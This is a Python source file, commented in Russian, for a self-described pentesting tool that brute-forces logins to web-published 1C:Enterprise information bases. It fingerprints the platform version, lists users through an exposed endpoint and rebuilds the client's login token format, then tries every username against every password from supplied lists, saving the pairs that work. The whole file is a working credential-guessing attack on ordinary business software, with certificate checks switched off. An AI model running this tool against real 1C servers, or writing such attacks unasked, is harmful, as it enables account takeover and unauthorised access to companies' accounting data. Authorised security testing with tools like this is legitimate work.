import base64
import hashlib
import zlib
import struct
import requests
import re
import argparse
import os
import logging
import sys
import secrets
from urllib.parse import urlparse
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

# Подавляем предупреждения о самоподписанных сертификатах (корпоративные 1С)
try:
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except Exception:
    pass

# Настройка логирования
logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] %(message)s")

# Фиксированный IV для AES (используется для совместимости с 1С; для критичных применений используйте случайный IV)
FIXED_IV = bytes([157, 123, 154, 32, 105, 101, 187, 40, 6, 122, 72, 61, 178, 108, 113, 142])

# Переопределение обработчика исключений для корректного завершения работы при Ctrl+C
_original_excepthook = sys.excepthook
def custom_excepthook(exctype, value, traceback):
    if exctype == KeyboardInterrupt:
        logging.info("Выход...")
    else:
        _original_excepthook(exctype, value, traceback)
sys.excepthook = custom_excepthook

def sha1_base64(input_str: str) -> bytes:
    """
    Возвращает base64-кодированный SHA1-хеш от входной строки.
    """
    sha1_digest = hashlib.sha1(input_str.encode()).digest()
    return base64.b64encode(sha1_digest)

def sha256_digest(data: bytes) -> bytes:
    """
    Возвращает SHA256-хеш от входных данных.
    """
    return hashlib.sha256(data).digest()

def generate_auth_token(password: str, username: str) -> str:
    """
    Генерирует токен аутентификации.

    Алгоритм:
      1. Генерируется первый блок: 32 байта случайных данных шифруются AES-CBC с ключом, 
         полученным как sha256(sha1_base64(password)).
      2. Генерируется второй блок: ещё 32 байта случайных данных шифруются AES-CBC с ключом, 
         полученным как sha256(sha1_base64(password.upper())).
      3. Добавляется имя пользователя с указанием его длины (4 байта, little-endian).
      4. Вычисляется CRC32 для сформированного набора байт и добавляется (4 байта, little-endian).
      5. Итоговый набор байт кодируется в base64 и возвращается.
    """
    token_bytes = bytearray()
    
    # Версия/идентификатор токена
    token_bytes.append(1)
    
    # Первый блок шифрования
    random_block1 = secrets.token_bytes(32)
    key1 = sha256_digest(sha1_base64(password))
    cipher1 = AES.new(key1, AES.MODE_CBC, iv=FIXED_IV)
    encrypted_block1 = cipher1.encrypt(pad(random_block1, AES.block_size))
    token_bytes.append(len(encrypted_block1))
    token_bytes.extend(encrypted_block1)
    
    # Второй блок шифрования
    random_block2 = secrets.token_bytes(32)
    key2 = sha256_digest(sha1_base64(password.upper()))
    cipher2 = AES.new(key2, AES.MODE_CBC, iv=FIXED_IV)
    encrypted_block2 = cipher2.encrypt(pad(random_block2, AES.block_size))
    token_bytes.append(len(encrypted_block2))
    token_bytes.extend(encrypted_block2)
    
    # Добавление имени пользователя: сначала 4 байта длины, затем само имя
    username_bytes = username.encode()
    token_bytes.extend(struct.pack("<I", len(username_bytes)))
    token_bytes.extend(username_bytes)
    
    # Вычисление и добавление контрольной суммы CRC32 (4 байта, little-endian)
    checksum = zlib.crc32(token_bytes)
    token_bytes.extend(struct.pack("<I", checksum))
    
    return base64.b64encode(token_bytes).decode()

# --- Определение версии/локали/адресов (универсально для разных версий 1С) ---

VERSION_PATTERNS = [
    re.compile(r'(?i)\b(?:var|let|const)?\s*version\s*=\s*["\'](8\.\d+\.\d+\.\d{2,5})["\']'),
    re.compile(r'(?i)\bsysver\s*=\s*["\']?(8\.\d+\.\d+\.\d{2,5})'),
    re.compile(r'(?i)["\']?version["\']?\s*[:=]\s*["\']?(8\.\d+\.\d+\.\d{2,5})'),
    re.compile(r'\b(8\.\d+\.\d+\.\d{2,5})\b'),
]

LOCALE = ""
URL_INFO = ("", "")  # (given, root) после нормализации
LOGIN_CANDIDATES = []
USERS_CANDIDATES = []
LOGIN_URL = ""


def find_version(text: str) -> str:
    for pat in VERSION_PATTERNS:
        m = pat.search(text)
        if m:
            return m.group(1)
    return ""


def detect_locale(text: str) -> str:
    patterns = [
        r'(?i)vl=([a-z]{2}_[a-z]{2})',
        r'(?i)/([a-z]{2}_[a-z]{2})/(?:e1cib|authform|mainform)',
        r'(?i)(?:href|src|action)\s*=\s*["\'][^"\']*?/([a-z]{2}_[a-z]{2})(?:/|["\'?&#\s]|$)',
        r'(?i)["\']([a-z]{2}_[a-z]{2})["\']',
    ]
    for pat in patterns:
        m = re.search(pat, text)
        if m:
            a, b = m.group(1).lower().split("_")
            return f"{a}_{b.upper()}"
    return ""


def normalize_url(raw: str):
    raw = raw.strip()
    if "://" not in raw:
        raw = "https://" + raw
    p = urlparse(raw)
    path = p.path.rstrip("/")
    for suf in ("/index.html", "/index.htm", "/default.htm", "/authform.html", "/mainform.html"):
        if path.lower().endswith(suf):
            path = path[: -len(suf)]
            break
    i = path.lower().find("/e1cib")
    if i >= 0:
        path = path[:i]
    path = path.rstrip("/")
    segs = [s for s in path.split("/") if s]
    locale_in = ""
    locale_re = re.compile(r'^[a-zA-Z]{2}_[a-zA-Z]{2}$')
    if segs and locale_re.match(segs[-1]):
        a, b = segs[-1].lower().split("_")
        locale_in = f"{a}_{b.upper()}"
        root_segs = segs[:-1]
    else:
        root_segs = segs
    host = f"{p.scheme}://{p.netloc}"
    given = host + ("/" + "/".join(segs) if segs else "")
    root = host + ("/" + "/".join(root_segs) if root_segs else "")
    return given, root, locale_in


def endpoint_candidates(kind: str, given: str, root: str, locale: str) -> list:
    bases = [given] + ([root] if root != given else [])
    locales = []
    for l in ([locale] if locale else []) + ["ru_RU", "en_US"]:
        if l and l not in locales:
            locales.append(l)
    out = []

    def add(u):
        if u and u not in out:
            out.append(u)

    for b in bases:
        last = urlparse(b).path.rstrip("/").rsplit("/", 1)[-1]
        if re.match(r'^[a-zA-Z]{2}_[a-zA-Z]{2}$', last):
            add(f"{b}/e1cib/{kind}")
            continue
        for l in locales:
            add(f"{b}/{l}/e1cib/{kind}")
        add(f"{b}/e1cib/{kind}")
    return out


def get_version(url: str) -> str:
    """
    Определяет версию 1С и локаль публикации. Пробует корень публикации,
    authform.html/mainform.html и языковые разделы; понимает шаблоны
    var VERSION / var version / sysver= / "version": и просто 8.x.x.x.
    """
    global LOCALE
    given, root, locale_in = normalize_url(url)
    if locale_in:
        LOCALE = locale_in
    version = ""

    def probe(u: str) -> str:
        nonlocal version
        try:
            response = requests.get(u, timeout=30, verify=False)
        except Exception as e:
            logging.debug("GET %s: %s", u, e)
            return ""
        if response.status_code != 200:
            return ""
        text = response.text
        if not LOCALE:
            loc = detect_locale(text)
            if loc:
                LOCALE = loc
        ver = find_version(text)
        if ver and not version:
            version = ver
        return text

    roots = [root] + ([given] if given != root else [])
    for r in roots:
        probe(r + "/")
        if version:
            break
    if not version:
        locs = []
        for l in ([LOCALE] if LOCALE else []) + ["ru_RU", "en_US"]:
            if l not in locs:
                locs.append(l)
        candidates = []
        for r in roots:
            candidates += [r + "/authform.html", r + "/mainform.html"]
            candidates += [r + "/" + l + "/" for l in locs]
        for u in candidates:
            probe(u)
            if version:
                break
    if not version:
        logging.error("Не удалось определить версию из ответа сервера (нет шаблонов var version/sysver/8.x.x.x). Запустите с --version 8.3.xx.xxxx или проверьте URL.")
    return version

def version_tuple(version: str):
    try:
        return tuple(int(x) for x in version.split(".")[:3])
    except Exception:
        return (99, 0, 0)


def cred_format(version: str) -> str:
    """
    Формат cred по версии платформы:
      < 8.3.14      — 'legacy': cred=base64("user:password") в query;
      8.3.14–8.3.21 — 'bs':     cred=base64("user\\x08password") в query (проверено на 8.3.17.1549);
      >= 8.3.22     — 'token':  AES-токен в JSON-теле {"cred": ...} (проверено на 8.3.27.2130).
    Точный формат лучше проверять по JS цели: scripts/mod_main_loader.js?sysver=<ver>.
    """
    v = version_tuple(version)
    if v >= (8, 3, 22):
        return "token"
    if v >= (8, 3, 14):
        return "bs"
    return "legacy"


def is_legacy_protocol(version: str) -> bool:
    """Совместимость: cred в query-строке (legacy или bs)."""
    return cred_format(version) != "token"


import uuid as _uuid
CLIENT_ID = str(_uuid.uuid4())


def authenticate(url: str, version: str, credentials, username: str = "", password: str = "") -> bool:
    """
    Пытается аутентифицироваться на сервере. Перебирает кандидатов URL входа
    (с локалью и без) и запоминает рабочий.
      legacy: cred=base64("user:password") в query, пустое тело;
      bs:     cred=base64("user\\x08password") в query, пустое тело;
      token:  AES-токен в JSON-теле {"cred": ...}.
    Во все запросы добавляется clnId (как в веб-клиенте; на 8.3.17 обязателен).
    """
    global LOGIN_URL
    fmt = cred_format(version)
    cands = ([LOGIN_URL] if LOGIN_URL else []) + [u for u in LOGIN_CANDIDATES if u != LOGIN_URL]
    query = f"version={version}" + (f"&vl={LOCALE}" if LOCALE else "") + f"&clnId={CLIENT_ID}"
    if fmt in ("legacy", "bs"):
        sep = ":" if fmt == "legacy" else "\x08"
        cred = base64.b64encode(f"{username}{sep}{password}".encode()).decode()
        query += f"&cred={cred}"
        body = None
    else:
        body = {"cred": credentials}
    for u in cands:
        try:
            response = requests.post(f"{u}?{query}", json=body, timeout=30, verify=False)
        except Exception as e:
            logging.error("Ошибка при аутентификации (%s): %s", u, e)
            continue
        if response.status_code in (404, 405, 411, 415):
            continue
        LOGIN_URL = u
        return response.status_code == 200
    return False

def fetch_users(url: str) -> list:
    """
    Получает список пользователей из информационной базы.
    """
    for u in USERS_CANDIDATES:
        try:
            response = requests.get(u, timeout=30, verify=False)
        except Exception as e:
            logging.error("Не удалось получить список пользователей (%s): %s", u, e)
            continue
        if response.status_code != 200:
            continue
        low = response.text.lower()
        if "<html" in low or "<!doctype" in low:
            continue
        users = [user.strip() for user in response.text.lstrip("\ufeff").splitlines() if user.strip("\ufeff \t\r\n")]
        if users:
            return users
    logging.error("Не удалось получить список пользователей (проверены %s).", ", ".join(USERS_CANDIDATES))
    return []

def check_credentials(username: str, password: str, url: str, version: str) -> bool:
    """
    Проверяет, действительны ли переданные имя пользователя и пароль.
    """
    if is_legacy_protocol(version):
        return authenticate(url, version, None, username, password)
    token = generate_auth_token(password, username)
    return authenticate(url, version, token, username, password)

def load_users(args, url: str) -> list:
    """
    Загружает пользователей из аргументов командной строки, файла или через запрос к серверу.
    """
    users = []
    if args.user:
        users.append(args.user)
    if args.users:
        if os.path.exists(args.users):
            with open(args.users, encoding="utf-8") as f:
                file_users = [line.strip() for line in f if line.strip()]
                users.extend(file_users)
        else:
            logging.warning(f"Файл с пользователями {args.users} не существует!")
    if args.get:
        fetched_users = fetch_users(url)
        if fetched_users:
            users.extend(fetched_users)
    users = list(set(users))
    users.sort()
    return users

def load_passwords(args) -> list:
    """
    Загружает пароли из аргументов командной строки или файла.
    """
    passwords = []
    if args.password is not None:
        passwords.append(args.password)
    if args.passwords:
        if os.path.exists(args.passwords):
            with open(args.passwords, encoding="utf-8") as f:
                file_passwords = [line.strip() for line in f if line.strip()]
                passwords.extend(file_passwords)
        else:
            logging.warning(f"Файл с паролями {args.passwords} не существует!")
    return passwords

def main():
    global LOCALE, URL_INFO, LOGIN_CANDIDATES, USERS_CANDIDATES, LOGIN_URL
    parser = argparse.ArgumentParser(
        description="Пентестерский инструмент для перебора учетных данных 1С информационной базы."
    )
    parser.add_argument("url", help="URL 1С информационной базы")
    parser.add_argument("-u", dest="user", help="Имя пользователя для проверки пароля")
    parser.add_argument("-U", dest="users", help="Файл со списком пользователей")
    parser.add_argument("-p", dest="password", help="Пароль для перебора")
    parser.add_argument("-P", dest="passwords", help="Файл со списком паролей")
    parser.add_argument("-l", dest="get", action="store_true", default=False,
                        help="Получить список пользователей из информационной базы")
    parser.add_argument("-o", dest="output", help="Файл для сохранения результатов")
    parser.add_argument("--version", dest="version", help="Версия 1С вручную (напр. 8.3.24.1691)")
    parser.add_argument("--locale", dest="locale", help="Язык публикации (ru_RU, en_US ...)")
    args = parser.parse_args()

    url = (args.url or "").strip()
    if not url:
        logging.critical("URL не указан!")
        sys.exit(1)
    if "://" not in url:
        url = "https://" + url

    version = get_version(url)
    if args.locale:
        LOCALE = args.locale
    if args.version:
        version = args.version
    given, root, _ = normalize_url(url)
    URL_INFO = (given, root)
    LOGIN_CANDIDATES = endpoint_candidates("login", given, root, LOCALE)
    USERS_CANDIDATES = endpoint_candidates("users", given, root, LOCALE)
    logging.info(f"Цель: {given}  локаль: {LOCALE or '-'}")

    only_users = args.get and not args.user and not args.users and args.password is None and not args.passwords
    if not version:
        logging.error(f"Не удалось определить версию! URL: {url}. Укажите --version 8.3.xx.xxxx или проверьте URL публикации.")
        if not only_users:
            sys.exit(1)
    else:
        logging.info(f"Версия: {version}")

    # Режим только получения списка пользователей
    if only_users:
        users = fetch_users(url)
        if not users:
            logging.critical("Не удалось получить список пользователей!")
            sys.exit(1)
        logging.info(f"Найдено пользователей: {len(users)}")
        for user in users:
            print(user)
        if args.output:
            with open(args.output, "w", encoding="utf-8") as f:
                f.write("\n".join(users))
            logging.info(f"Список пользователей сохранён в {args.output}")
        sys.exit(0)

    users = load_users(args, url)
    if not users:
        logging.critical("Пользователи не загружены!")
        sys.exit(1)

    passwords = load_passwords(args)
    if not passwords:
        logging.critical("Пароли не загружены!")
        sys.exit(1)

    # Перебор комбинаций пользователей и паролей
    results = []
    for password in passwords:
        for username in users:
            if check_credentials(username, password, url, version):
                result = f"{username}:{password}"
                results.append(result)
                logging.info(f"[+] Успешная аутентификация! Пользователь: {username}, Пароль: {password}")

    # Сохранение результатов в файл
    if args.output and results:
        with open(args.output, "w", encoding="utf-8") as f:
            f.write("\n".join(results))
        logging.info(f"Результаты сохранены в {args.output}")

if __name__ == "__main__":
    main()
